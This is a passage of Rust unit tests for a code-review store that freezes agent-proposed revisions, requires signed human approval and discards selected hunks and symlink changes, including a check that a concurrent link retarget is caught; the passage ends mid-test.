    /// #898 testing: when neither the move back nor the move to an orphan name works
    /// (`revs/` turned read-only), the revision stays as the tombstone, the error names
    /// it, and the sweep keeps it while `state.json` names the revision and `rev-3` has
    /// no `rev.json`; otherwise it is swept as before.
    #[test]
    fn a_stranded_tombstone_is_kept_while_the_state_names_its_revision() {
        use std::os::unix::fs::PermissionsExt;
        let env = Env::new("review-825-stranded");
        let revs = env.workspace.join("revs");
        let dir = rev3(&revs);
        let tomb = free_stage(&revs, 3, "del").unwrap();
        let mode = |m| fs::set_permissions(&revs, fs::Permissions::from_mode(m)).unwrap();
        let err = delete_aside(&dir, &tomb, || {
            mode(0o555);
            Err(root_missing("the project root /p is gone"))
        })
        .unwrap_err();
        mode(0o755);
        assert_eq!((err.status, reason(&err)), (409, "root_missing"));
        if dir.is_dir() {
            eprintln!("running as root: a read-only revs/ does not stop the rename");
            return;
        }
        let stranded = err.body["stranded_revision"].as_str().expect("named");
        assert_eq!(env.workspace.join(stranded), tomb);
        assert!(tomb.join("rev.json").is_file());

        let held = sweep_stale_stages(&env.workspace, |n| n == 3);
        assert_eq!(
            held,
            Swept {
                held: 1,
                ..Swept::default()
            }
        );
        assert!(tomb.join("tree/src/a.c").is_file(), "kept");
        // Not named by the state: an ordinary leftover tombstone, swept.
        let swept = sweep_stale_stages(&env.workspace, |n| n == 2);
        assert_eq!(
            swept,
            Swept {
                removed: 1,
                ..Swept::default()
            }
        );
        assert!(!tomb.exists());

        // Named, but `rev-3` holds a revision again: the tombstone is a leftover.
        let dir = rev3(&revs);
        let tomb = free_stage(&revs, 3, "del").unwrap();
        fs::create_dir_all(&tomb).unwrap();
        fs::write(tomb.join("rev.json"), "{}").unwrap();
        let swept = sweep_stale_stages(&env.workspace, |n| n == 3);
        assert_eq!(
            swept,
            Swept {
                removed: 1,
                ..Swept::default()
            }
        );
        assert!(dir.join("rev.json").is_file() && !tomb.exists());
        // Named, and only a propose stage of revision 3: never held.
        let stage = revs.join(format!(".rev-3.tmp-{}", dead_pid()));
        fs::create_dir_all(&stage).unwrap();
        fs::write(stage.join("rev.json"), "{}").unwrap();
        fs::remove_file(dir.join("rev.json")).unwrap();
        let swept = sweep_stale_stages(&env.workspace, |_| true);
        assert_eq!(
            swept,
            Swept {
                removed: 1,
                ..Swept::default()
            }
        );
        for (name, rev) in [
            (".rev-3.del-9", Some(3)),
            (".rev-12.del-9-2", Some(12)),
            (".rev-3.tmp-9", None),
            (".rev-3.del-", None),
            (".rev-x.del-9", None),
            ("rev-3.orphan-17", None),
        ] {
            assert_eq!(tombstone_rev(name), rev, "{name}");
        }
    }

    /// Through the store: a registration keeps a stranded tombstone of the revision
    /// `state.json` still names as latest.
    #[test]
    fn registering_again_keeps_a_tombstone_the_state_still_names() {
        let env = Env::new("review-825-stranded-store");
        env.write("src/a.c", "int a;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", "int a = 1;\n");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        let revs = env.review.join("projects/p1/revs");
        let tomb = revs.join(format!(".rev-1.del-{}", dead_pid()));
        fs::rename(revs.join("rev-1"), &tomb).unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        assert!(tomb.join("rev.json").is_file(), "{:?}", rev_dir_names(&env));
    }

    /// #825 follow-up: deleting the last revision with the root gone (or replaced) is
    /// refused before anything is deleted: the revision and `state.json` stay, and it
    /// deletes once the root is back.
    #[test]
    fn delete_last_revision_checks_the_root_first() {
        let env = Env::new("review-825-delete-missing-root");
        env.write("src/a.c", "int a;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", "int a = 1;\n");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        let state = env.review.join("projects/p1/state.json");
        let state_before = fs::read(&state).unwrap();
        let away = env.workspace.join("p1.away");
        fs::rename(&env.root, &away).unwrap();
        let err = store.delete_last_revision().unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "root_missing"));
        assert_eq!(rev_dir_names(&env), ["rev-1"], "not deleted");
        assert_eq!(fs::read(&state).unwrap(), state_before);
        assert_eq!(store.latest_rev(), 1);
        // Replaced by a symlink to another tree: refused too.
        std::os::unix::fs::symlink(&away, &env.root).unwrap();
        let err = store.delete_last_revision().unwrap_err();
        assert_eq!(err.status, 409, "{err:?}");
        assert_eq!(rev_dir_names(&env), ["rev-1"], "not deleted");
        fs::remove_file(&env.root).unwrap();
        fs::rename(&away, &env.root).unwrap();
        let ok = store.delete_last_revision().unwrap();
        assert_eq!(ok["deleted_revision"], 1);
        assert_eq!(store.latest_rev(), 0);
    }

    /// #825: a base directory that does not exist is an error, never an empty tree.
    #[test]
    fn a_missing_base_is_an_error_not_an_empty_tree() {
        let env = Env::new("review-825-missing-base");
        let gone = env.workspace.join("gone");
        let base = beneath::Base::plain(&gone);
        assert!(beneath::is_base_missing(&scan_tree(base).unwrap_err()));
        assert!(matches!(beneath::open(base, "a.c"), Err(e) if beneath::is_base_missing(&e)));
        assert!(!beneath::check(base).unwrap());
        assert!(beneath::hold(base).is_err());
        let err: ReviewError = scan_tree(base).unwrap_err().into();
        assert_eq!((err.status, reason(&err)), (409, "root_missing"));
    }

    /// #825: a baseline copy or frozen revision tree gone from the review store is never
    /// shown as an empty change set that can be signed. A revision whose tree is gone is
    /// tampered. Without a base commit, a view whose baseline copy is gone offers nothing
    /// to sign. With one, the old side is read from git, never from the copy, so the view
    /// is the same as before.
    #[test]
    fn a_missing_store_tree_is_not_signable_as_empty() {
        let rev1 = |store: &mut ReviewStore| {
            store.mark_dirty();
            let query = ViewQuery {
                rev: Some(1),
                ..ViewQuery::default()
            };
            store.view(&IrGraph::new(), Vec::new(), query).unwrap()
        };

        let env = Env::new("review-825-rev-tree-gone");
        env.write("src/a.c", &c_source("<"));
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<="));
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        assert_eq!(rev1(&mut store).tree_sha256.len(), 64);
        fs::remove_dir_all(env.review.join("projects/p1/revs/rev-1/tree")).unwrap();
        let v = rev1(&mut store);
        assert!(v.tree_tampered && v.tree_sha256.is_empty());

        let env = Env::new("review-825-git-baseline-gone");
        env.write("src/a.c", &c_source("<"));
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<="));
        let before = live_view(&mut store);
        fs::remove_dir_all(env.review.join("projects/p1/baseline")).unwrap();
        let after = live_view(&mut store);
        assert_eq!(shown_paths(&after), shown_paths(&before));
        assert_eq!(after.tree_sha256, before.tree_sha256);
        assert_eq!(after.tree_sha256.len(), 64);

        let env = Env::new("review-825-tree-baseline-gone");
        env.write("src/a.c", &c_source("<"));
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<="));
        assert!(!live_view(&mut store).base_unverified);
        fs::remove_dir_all(env.review.join("projects/p1/baseline")).unwrap();
        let v = live_view(&mut store);
        assert!(
            v.base_unverified && v.tree_sha256.is_empty(),
            "{:?}",
            shown_paths(&v)
        );
    }

    /// Tester perf case (run by hand, release build as shipped: `cargo test --release -p petard-control -- --ignored
    /// large_repo_timings --nocapture`): 20k files / 500 MB, then a 1 GB ignored core file.
    #[test]
    #[ignore]
    fn large_repo_timings() {
        let env = Env::new("review-782-perf");
        env.write(".gitignore", "core.*\n");
        let chunk = "x".repeat(25_000);
        for i in 0..20_000 {
            env.write(
                &format!("src/d{}/f{i}.c", i % 200),
                &format!("// {i}\n{chunk}\n"),
            );
        }
        let head = env.commit_all();
        let mut store = env.signed_store();
        let started = Instant::now();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        let register = started.elapsed();
        let source = store
            .session
            .as_ref()
            .unwrap()
            .state
            .baseline_source
            .clone();
        env.write("src/d0/f0.c", "int changed;\n");
        let mut timed = |label: &str| {
            let started = Instant::now();
            let v = live_view(&mut store);
            let took = started.elapsed();
            eprintln!("TIMING {label}: {took:.2?} files={:?}", shown_paths(&v));
            took
        };
        let first = timed("first view");
        let steady: Vec<Duration> = (0..3).map(|_| timed("view")).collect();
        let core = Command::new("sh")
            .arg("-c")
            .arg("head -c 1000000000 /dev/zero > core.1234")
            .current_dir(&env.root)
            .status()
            .unwrap();
        assert!(core.success());
        let with_core: Vec<Duration> = (0..3).map(|_| timed("view + 1 GB core")).collect();
        eprintln!(
            "TIMING register={register:.1?} baseline_source={source} first={first:.2?} steady={steady:.2?} with_core={with_core:.2?}"
        );
        assert_eq!(source, "git");
        assert!(steady
            .iter()
            .chain(&with_core)
            .all(|d| *d < Duration::from_secs(1)));
    }

    /// A file not shown line by line (binary, or over the line budget) shows its size and
    /// SHA-256; a one-line change in a large file is shown line by line.
    #[test]
    fn large_and_binary_files_show_what_they_hold() {
        let env = Env::new("review-782-large");
        let big: String = (0..30_000)
            .map(|i| format!("int v{i} = {i}; /* pad */\n"))
            .collect();
        env.write("src/big.c", &big);
        fs::write(env.root.join("img.bin"), [0u8, 1, 2, 3]).unwrap();
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        assert!(big.len() > diff_engine::MAX_FILE_BYTES);
        env.write(
            "src/big.c",
            &big.replace("int v777 = 777;", "int v777 = 778;"),
        );
        fs::write(env.root.join("img.bin"), [0u8, 9, 9]).unwrap();
        store.mark_dirty();
        let view = store.view(&ir, Vec::new(), ViewQuery::default()).unwrap();
        let big_f = view.files.iter().find(|f| f.path == "src/big.c").unwrap();
        assert!(!big_f.too_large, "a one-line change is shown");
        assert!(serde_json::to_string(&big_f.hunks)
            .unwrap()
            .contains("v777 = 778"));
        let bin = view.files.iter().find(|f| f.path == "img.bin").unwrap();
        assert!(bin.is_binary);
        assert_eq!(bin.size, Some(3));
        assert_eq!(bin.sha256.as_deref(), Some(sha256_hex(&[0, 9, 9]).as_str()));
    }

    #[test]
    fn a_signed_body_without_project_or_fingerprint_is_a_bad_request() {
        let (_env, mut store) = proposed("review-782-old-body");
        for body in [r#"{"revision":1}"#, r#"{"revision":1,"project_id":"p1"}"#] {
            let h = human_sig::sign(
                &test_keys::human(),
                "POST",
                APPROVE_TARGET,
                body.as_bytes(),
                human_sig::now_secs(),
            );
            let old = human_sig::stored_approval("POST", APPROVE_TARGET, body, |name| {
                h.pairs()
                    .iter()
                    .find(|(n, _)| *n == name)
                    .map(|(_, v)| v.to_string())
            });
            let err = store.approve(1, None, Some(&old)).unwrap_err();
            assert_eq!(err.status, 400, "{body}: {:?}", err.body);
        }
    }

    #[test]
    fn an_unsigned_legacy_approval_must_be_given_again_with_a_signature() {
        let (_env, mut store) = proposed("review-782-migrate");
        // Approved before approvals were signed (no request to keep).
        store.approve(1, None, None).unwrap();
        assert_eq!(signed_flag(&mut store, 1), Some(false));
        assert_eq!(commit_check(&mut store, 1).unwrap_err(), "approval_missing");
        // Unsigned it stays decided; the person's signed approval replaces it.
        assert_eq!(
            reason(&store.approve(1, None, None).unwrap_err()),
            "not_proposed"
        );
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        assert_eq!(signed_flag(&mut store, 1), Some(true));
        assert!(commit_check(&mut store, 1).is_ok());
        // A validly signed revision is not approved twice.
        let again = store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap_err();
        assert_eq!(reason(&again), "not_proposed");
    }

    /// Sixty numbered lines with the 5th, 30th and 55th changed: three separate hunks.
    fn three_hunk_text(changed: bool) -> String {
        (1..=60)
            .map(|i| {
                if changed && [5, 30, 55].contains(&i) {
                    format!("line {i} changed\n")
                } else {
                    format!("line {i}\n")
                }
            })
            .collect()
    }

    /// Revision `rev`'s recorded fingerprint, as the app shows and signs it ("" if none).
    fn frozen_sha(store: &ReviewStore, rev: u32) -> String {
        store
            .session
            .as_ref()
            .and_then(|s| s.revs.get(&rev))
            .and_then(|r| r.tree_sha256.clone())
            .unwrap_or_default()
    }

    fn rev_ids(store: &mut ReviewStore, ir: &IrGraph) -> BTreeMap<String, (String, Vec<String>)> {
        let view = store.view(ir, vec![], ViewQuery::default()).unwrap();
        view.files
            .iter()
            .map(|f| {
                let hunks = f.hunks.iter().map(|h| h.id.clone()).collect();
                (f.path.clone(), (f.file_id.clone(), hunks))
            })
            .collect()
    }

    /// #986: a discard puts exactly the named hunks and files back to the base in the
    /// working tree, freezes the rest as the next revision (the person's), and marks the
    /// discarded revision superseded. Hunks it kept keep their ids.
    #[test]
    fn discard_takes_hunks_back_and_freezes_the_rest() {
        let env = Env::new("review-discard");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/b.c", "int b;\n");
        fs::write(env.root.join("src/blob.bin"), b"\0base").unwrap();
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        env.write("src/b.c", "int b = 2;\n");
        env.write("src/new.c", "int n;\n");
        fs::write(env.root.join("src/blob.bin"), b"\0agent").unwrap();
        store.propose(&ir, &[], &args("three changes")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let (_, a_hunks) = &ids["src/a.c"];
        assert_eq!(a_hunks.len(), 3);
        let discard = vec![
            a_hunks[1].clone(),
            ids["src/new.c"].0.clone(),
            ids["src/blob.bin"].0.clone(),
        ];
        let fb = store
            .discard_hunks(
                &ir,
                "p1",
                1,
                &frozen_sha(&store, 1),
                &discard,
                Some("  keep the middle  "),
                None,
            )
            .unwrap();
        assert_eq!(
            (fb["revision"].as_u64(), fb["from_rev"].as_u64()),
            (Some(2), Some(1))
        );
        assert_eq!(fb["decision"], "discard");
        assert_eq!(fb["note"], "keep the middle");
        assert_eq!(fb["hunks"].as_array().unwrap().len(), 3);
        let mid = fb["hunks"]
            .as_array()
            .unwrap()
            .iter()
            .find(|h| h["path"] == "src/a.c")
            .unwrap();
        assert_eq!(
            (mid["start"].as_u64(), mid["end"].as_u64()),
            (Some(27), Some(33))
        );
        assert_eq!(mid["lines"], json!(["-line 30", "+line 30 changed"]));

        let mut want: Vec<String> = three_hunk_text(true).lines().map(String::from).collect();
        want[29] = "line 30".into();
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            want.join("\n") + "\n"
        );
        assert!(
            !env.root.join("src/new.c").exists(),
            "an added file discarded is removed"
        );
        assert_eq!(fs::read(env.root.join("src/blob.bin")).unwrap(), b"\0base");
        assert_eq!(
            fs::read_to_string(env.root.join("src/b.c")).unwrap(),
            "int b = 2;\n"
        );

        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            (view.revision, view.status),
            (2, ProjectionStatus::Proposed)
        );
        let history: Vec<_> = view.history.iter().map(|h| (h.rev, h.status)).collect();
        assert_eq!(
            history,
            [
                (1, ProjectionStatus::Superseded),
                (2, ProjectionStatus::Proposed)
            ]
        );
        assert_eq!(
            view.history[0].note.as_deref(),
            Some("3 changes discarded by the person; see rev 2")
        );
        let after = rev_ids(&mut store, &ir);
        assert_eq!(after["src/a.c"].1, [a_hunks[0].clone(), a_hunks[2].clone()]);
        assert!(!after.contains_key("src/new.c") && !after.contains_key("src/blob.bin"));
        let rec: Value = serde_json::from_slice(
            &fs::read(env.review.join("projects/p1/revs/rev-2/rev.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(rec["origin"]["author"], "human");
        assert_eq!(rec["origin"]["reason"], "discard");
        assert_eq!(rec["origin"]["from_rev"], 1);
        // The next revision is the person's to approve like any other.
        assert_eq!(store.approve(2, None, None).unwrap()["decision"], "approve");
    }

    /// #1035: a discard on a revision that also retargets a link is checked against the
    /// whole planned tree, files and link changes, so it succeeds and N+1 keeps the link
    /// change; before, the files-only check called it drifted and rolled it back.
    #[cfg(unix)]
    #[test]
    fn a_discard_keeps_the_revisions_link_change() {
        let env = Env::new("review-1035-discard-link");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/other.c", "int other;\n");
        std::os::unix::fs::symlink("a.c", env.root.join("src/t.h")).unwrap();
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        retarget(&env, "src/t.h", "other.c");
        store.propose(&ir, &[], &args("hunks and a link")).unwrap();
        let link = |store: &ReviewStore, rev: u32| {
            store
                .session
                .as_ref()
                .and_then(|s| s.revs.get(&rev))
                .and_then(|r| r.links.clone())
        };
        let retargeted = Some(vec![ExportLink {
            rel: "src/t.h".into(),
            target: Some("other.c".into()),
        }]);
        assert_eq!(link(&store, 1), retargeted);
        let ids = rev_ids(&mut store, &ir);
        let middle = ids["src/a.c"].1[1].clone();
        let fb = store
            .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &[middle], None, None)
            .unwrap_or_else(|e| panic!("{}", e.body));
        assert_eq!(fb["revision"].as_u64(), Some(2));
        let mut want: Vec<String> = three_hunk_text(true).lines().map(String::from).collect();
        want[29] = "line 30".into();
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            want.join("\n") + "\n"
        );
        assert_eq!(
            fs::read_link(env.root.join("src/t.h")).unwrap(),
            Path::new("other.c")
        );
        assert_eq!(link(&store, 2), retargeted, "N+1 keeps the link change");
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            (view.revision, view.status),
            (2, ProjectionStatus::Proposed)
        );
        assert_eq!(
            fb["tree_sha256"].as_str(),
            Some(frozen_sha(&store, 2).as_str())
        );
    }

    /// The link changes of revision `rev` as frozen, none for none.
    fn rev_links(store: &ReviewStore, rev: u32) -> Vec<ExportLink> {
        store
            .session
            .as_ref()
            .and_then(|s| s.revs.get(&rev))
            .and_then(|r| r.links.clone())
            .unwrap_or_default()
    }

    /// aebb (#1035 round 10): a link change's hunk or file id was `400 unknown_hunk`, so
    /// Discard selected with a link selected failed, and Accept selected with a link left
    /// unselected too. Each kind of link change (retarget, add, delete), alone and with a
    /// file hunk, goes back to the base commit's link in the working tree, N+1 freezes
    /// what is left, and it approves.
    #[cfg(unix)]
    #[test]
    fn a_link_change_is_discarded_back_to_the_base() {
        use std::os::unix::fs::symlink;
        for kind in ["retarget", "add", "delete"] {
            for with_file in [false, true] {
                let case = format!("{kind} with_file={with_file}");
                let env = Env::new("review-1035-discard-link-kinds");
                env.write("src/a.c", &three_hunk_text(false));
                env.write("src/other.c", "int other;\n");
                if kind != "add" {
                    symlink("a.c", env.root.join("src/t.h")).unwrap();
                }
                let ir = IrGraph::new();
                let mut store = env.store();
                store
                    .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
                    .unwrap();
                env.write("src/a.c", &three_hunk_text(true));
                match kind {
                    "retarget" => retarget(&env, "src/t.h", "other.c"),
                    "add" => symlink("other.c", env.root.join("src/t.h")).unwrap(),
                    _ => fs::remove_file(env.root.join("src/t.h")).unwrap(),
                }
                store.propose(&ir, &[], &args("a link and hunks")).unwrap();
                assert_eq!(rev_links(&store, 1).len(), 1, "{case}");
                let ids = rev_ids(&mut store, &ir);
                let (link_file, link_hunks) = ids
                    .get("src/t.h")
                    .cloned()
                    .unwrap_or_else(|| panic!("{case}: no link change shown: {ids:?}"));
                // The link by a hunk id alone (as the person selects it), by its file id
                // beside a file hunk.
                let named = if with_file {
                    vec![link_file, ids["src/a.c"].1[1].clone()]
                } else {
                    vec![link_hunks[0].clone()]
                };
                let fb = store
                    .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &named, None, None)
                    .unwrap_or_else(|e| panic!("{case}: {}", e.body));
                assert_eq!(fb["revision"].as_u64(), Some(2), "{case}");
                let link = env.root.join("src/t.h");
                match kind {
                    "add" => assert!(link.symlink_metadata().is_err(), "{case}: still there"),
                    _ => assert_eq!(fs::read_link(&link).unwrap(), Path::new("a.c"), "{case}"),
                }
                assert_eq!(rev_links(&store, 2), Vec::new(), "{case}: N+1 has no link");
                let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
                assert_eq!(shown_paths(&view), vec!["src/a.c:Modified"], "{case}");
                assert_eq!(
                    (view.revision, view.status),
                    (2, ProjectionStatus::Proposed),
                    "{case}"
                );
                let mut want: Vec<String> =
                    three_hunk_text(true).lines().map(String::from).collect();
                if with_file {
                    want[29] = "line 30".into();
                }
                assert_eq!(
                    fs::read_to_string(env.root.join("src/a.c")).unwrap(),
                    want.join("\n") + "\n",
                    "{case}"
                );
                assert_eq!(
                    fb["tree_sha256"].as_str(),
                    Some(frozen_sha(&store, 2).as_str()),
                    "{case}"
                );
                // Accept selected: N+1 is the person's to approve.
                assert_eq!(
                    store.approve(2, None, None).unwrap()["decision"],
                    "approve",
                    "{case}"
                );
            }
        }
    }

    /// aebb (#1035 round 10): `empty_diff` counted files only, so discarding every file
    /// hunk of a revision that also changes links was refused. N+1 is the links alone;
    /// discarding the links too is still `409 empty_diff`, and leaves the tree alone.
    #[cfg(unix)]
    #[test]
    fn discarding_every_file_hunk_leaves_the_link_changes() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1035-discard-files-keep-links");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/other.c", "int other;\n");
        symlink("a.c", env.root.join("src/t.h")).unwrap();
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        retarget(&env, "src/t.h", "other.c");
        symlink("a.c", env.root.join("src/n.h")).unwrap();
        store.propose(&ir, &[], &args("hunks and links")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let everything: Vec<String> = ids.values().map(|(file, _)| file.clone()).collect();
        assert_eq!(everything.len(), 3, "{ids:?}");
        let refused = store
            .discard_hunks(
                &ir,
                "p1",
                1,
                &frozen_sha(&store, 1),
                &everything,
                None,
                None,
            )
            .unwrap_err();
        assert_eq!((refused.status, reason(&refused)), (409, "empty_diff"));
        assert_eq!(
            fs::read_link(env.root.join("src/t.h")).unwrap(),
            Path::new("other.c")
        );
        let file_hunks = ids["src/a.c"].1.clone();
        let fb = store
            .discard_hunks(
                &ir,
                "p1",
                1,
                &frozen_sha(&store, 1),
                &file_hunks,
                None,
                None,
            )
            .unwrap_or_else(|e| panic!("{}", e.body));
        assert_eq!(fb["revision"].as_u64(), Some(2));
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(false)
        );
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            shown_paths(&view),
            vec!["src/n.h:Added", "src/t.h:Modified"],
            "N+1 is the link changes alone"
        );
        assert_eq!(rev_links(&store, 2), rev_links(&store, 1));
        assert_eq!(
            fb["tree_sha256"].as_str(),
            Some(frozen_sha(&store, 2).as_str())
        );
        assert_eq!(store.approve(2, None, None).unwrap()["decision"], "approve");
    }

    /// #1035 round 10 self-attack: an agent that retargets the link while the discard
    /// writes is caught by the link's exact target: `409 drifted`, the file already
    /// written is put back, the agent's link is left as it made it, and no revision is
    /// frozen.
    #[cfg(unix)]
    #[test]
    fn a_link_retargeted_during_its_discard_is_drifted() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1035-discard-link-race");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/other.c", "int other;\n");
        symlink("a.c", env.root.join("src/t.h")).unwrap();
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        retarget(&env, "src/t.h", "other.c");
        store.propose(&ir, &[], &args("a link and hunks")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let named = vec![ids["src/a.c"].1[1].clone(), ids["src/t.h"].0.clone()];
        let root = env.root.clone();
        let fired = std::rc::Rc::new(std::cell::Cell::new(false));
        let hook_fired = fired.clone();
        crate::beneath::TEST_BEFORE_OPEN.with(|h| {
            *h.borrow_mut() = Some(Box::new(move |rel: &str| {
                // Once the file is written: the scans before the writes open it too.
                let written =
                    fs::read_to_string(root.join("src/a.c")).ok() != Some(three_hunk_text(true));
                if rel == "src/t.h" && written && !hook_fired.get() {
                    hook_fired.set(true);
                    fs::remove_file(root.join("src/t.h")).unwrap();
                    symlink("evil.c", root.join("src/t.h")).unwrap();
                }
            }));
        });
        let e = store
            .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &named, None, None)
            .unwrap_err();
        crate::beneath::TEST_BEFORE_OPEN.with(|h| *h.borrow_mut() = None);
        assert!(fired.get(), "the retarget ran");
        assert_eq!((e.status, reason(&e)), (409, "drifted"), "{}", e.body);
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(true),
            "the file written is put back"
        );
        assert_eq!(
            fs::read_link(env.root.join("src/t.h")).unwrap(),
            Path::new("evil.c")
        );
        assert_eq!(store.latest_rev(), 1);
    }

    /// aebb (#1035 round 10) in a continued review: the base link's old side is the
    /// verified baseline's (`repinned_base_files`), and a discarded retarget puts it back.
    #[cfg(unix)]
    #[test]
    fn a_continued_review_discards_a_link_back_to_the_baseline() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-1035-repin-discard-link");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/other.c", "int other;\n");
        symlink("a.c", env.root.join("src/t.h")).unwrap();
        let head = env.commit_all();
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &ir)
            .unwrap();
        env.write("src/b.c", "int b;\n");
        agent_commit(&env, "agent");
        let agents = env.head();
        fs::remove_file(
            env.root
                .join(".git/objects")
                .join(&head[..2])
                .join(&head[2..]),
        )
        .unwrap();
        drop(store);
        let mut store = env.reload_at(&head);
        store.repin_base("p1", &agents, &ir).unwrap();
        retarget(&env, "src/t.h", "other.c");
        env.write("src/a.c", &three_hunk_text(true));
        store.propose(&ir, &[], &args("continued")).unwrap();
        let ids = rev_ids(&mut store, &ir);
        let link = ids["src/t.h"].1[0].clone();
        let fb = store
            .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &[link], None, None)
            .unwrap_or_else(|e| panic!("{}", e.body));
        assert_eq!(fb["revision"].as_u64(), Some(2));
        assert_eq!(
            fs::read_link(env.root.join("src/t.h")).unwrap(),
            Path::new("a.c")
        );
        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        assert_eq!(
            shown_paths(&view),
            vec!["src/a.c:Modified", "src/b.c:Added"]
        );
        assert_eq!(rev_links(&store, 2), Vec::new());
    }

    /// aebb (#1035 round 11): in a continued review a type change, a file where the base
    /// had a link (`src/b.c`) or a link where it had a file (`src/e.h`), got other ids in
    /// Discard than in the view, so naming it was `400 unknown_hunk`. Both build their
    /// change set in one function now: each is discarded by its file id and by its hunk
    /// id, and Accept selected leaving it unchecked approves N+1 with the other.
    #[cfg(unix)]
    #[test]
    fn a_continued_review_discards_type_changes_by_any_id() {
        use std::os::unix::fs::symlink;
        for path in ["src/b.c", "src/e.h"] {
            for by_file in [true, false] {
                let case = format!("{path} by_file={by_file}");
                let env = Env::new("review-1035-repin-type-change");
                env.write("src/a.c", &three_hunk_text(false));
                env.write("src/e.h", "int e;\n");
                symlink("a.c", env.root.join("src/b.c")).unwrap();
                let head = env.commit_all();
                let ir = IrGraph::new();
                let mut store = env.signed_store();
                store
                    .register_session("p1", &env.root, Some(&head), &ir)
                    .unwrap();
                env.write("src/x.c", "int x;\n");
                agent_commit(&env, "agent");
                let agents = env.head();
                fs::remove_file(
                    env.root
                        .join(".git/objects")
                        .join(&head[..2])
                        .join(&head[2..]),
                )
                .unwrap();
                drop(store);
                let mut store = env.reload_at(&head);
                store.repin_base("p1", &agents, &ir).unwrap();
                fs::remove_file(env.root.join("src/b.c")).unwrap();
                env.write("src/b.c", "int b;\n");
                fs::remove_file(env.root.join("src/e.h")).unwrap();
                symlink("a.c", env.root.join("src/e.h")).unwrap();
                store.propose(&ir, &[], &args("type changes")).unwrap();
                let ids = rev_ids(&mut store, &ir);
                let (file, hunks) = ids
                    .get(path)
                    .cloned()
                    .unwrap_or_else(|| panic!("{case}: not shown: {ids:?}"));
                let named = if by_file {
                    vec![file]
                } else {
                    vec![hunks
                        .first()
                        .cloned()
                        .unwrap_or_else(|| panic!("{case}: no hunk"))]
                };
                let fb = store
                    .discard_hunks(&ir, "p1", 1, &frozen_sha(&store, 1), &named, None, None)
                    .unwrap_or_else(|e| panic!("{case}: {}", e.body));
                assert_eq!(fb["revision"].as_u64(), Some(2), "{case}");
                let (kept, kept_kind) = if path == "src/b.c" {
                    assert_eq!(
                        fs::read_link(env.root.join("src/b.c")).unwrap(),
                        Path::new("a.c"),
                        "{case}"
                    );
                    ("src/e.h", "Modified")
                } else {
                    let meta = env.root.join("src/e.h").symlink_metadata().unwrap();
                    assert!(meta.is_file(), "{case}");
                    assert_eq!(
                        fs::read_to_string(env.root.join("src/e.h")).unwrap(),
                        "int e;\n"
                    );
                    ("src/b.c", "Modified")
                };
                let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
                // Files first, then link changes, as the view lists them.
                let mut shown_now = shown_paths(&view);
                shown_now.sort();
                assert_eq!(
